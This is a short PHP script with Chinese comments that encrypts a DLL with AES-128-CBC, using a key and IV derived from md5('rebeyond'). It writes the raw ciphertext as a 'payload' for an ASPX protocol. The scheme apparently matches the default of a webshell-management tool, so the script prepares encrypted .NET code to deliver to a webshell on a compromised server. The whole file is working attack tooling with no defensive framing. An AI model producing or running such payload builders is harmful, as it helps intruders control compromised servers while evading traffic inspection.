<?php
// 生成 raw 密文 payload：body = AES-128-CBC(key, IV=key, PKCS7) 加密的 DLL 字节（ASPX 协议无 base64 层）
if ($argc < 3) { fwrite(STDERR, "用法: php make_payload.php <dll> <输出>\n"); exit(1); }
list(, $dll, $outp) = $argv;
$key = substr(md5("rebeyond"), 0, 16);
$cls = file_get_contents($dll);
$enc = openssl_encrypt($cls, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $key);
file_put_contents($outp, $enc); // raw 密文，非 base64
echo "payload: " . strlen($enc) . "B(raw)\n";
